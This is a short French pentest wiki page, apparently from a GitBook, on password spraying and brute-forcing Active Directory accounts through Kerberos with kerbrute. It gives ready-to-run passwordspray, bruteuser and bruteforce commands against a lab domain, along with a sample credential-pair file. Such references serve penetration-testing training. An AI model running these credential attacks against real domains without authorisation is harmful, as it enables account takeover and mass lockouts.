---
icon: ticket
---

# Pulvérisation de mots de passe avec Kerberos

### Principe

Le **password spraying** consiste à tester un même mot de passe sur plusieurs utilisateurs.

Contrairement à une brute force classique, on évite de tester beaucoup de mots de passe sur un seul compte, ce qui réduit le risque de verrouillage de compte.

### Password spray avec Kerbrute

Exemple avec un mot de passe spécifique :

{% code overflow="wrap" %}
```bash
kerbrute passwordspray -d whoami.local --dc dc01.whoami.local usernames.txt 'Password123'
```
{% endcode %}

Cette commande teste le mot de passe `Password123` sur tous les utilisateurs listés dans `usernames.txt`.

<figure><img src="../../.gitbook/assets/image (3282).png" alt=""><figcaption></figcaption></figure>

### Brute force sur un utilisateur précis

Si on veut tester plusieurs mots de passe sur un utilisateur spécifique :

{% code overflow="wrap" %}
```bash
kerbrute bruteuser -d whoami.local --dc dc01.whoami.local passwords.txt Administrador
```
{% endcode %}

Ici, `passwords.txt` contient une liste de mots de passe.

<figure><img src="../../.gitbook/assets/image (3283).png" alt=""><figcaption></figcaption></figure>

### Brute force avec couples utilisateur/mot de passe

On peut aussi utiliser un fichier contenant des couples au format :

```
username:password
```

Exemple :

```
Administrator:password12345
Jordan:hello1453
user1:Password123
```

Commande :

{% code overflow="wrap" %}
```bash
kerbrute bruteforce -d whoami.local --dc dc01.whoami.local user_pw_file.txt
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3284).png" alt=""><figcaption></figcaption></figure>
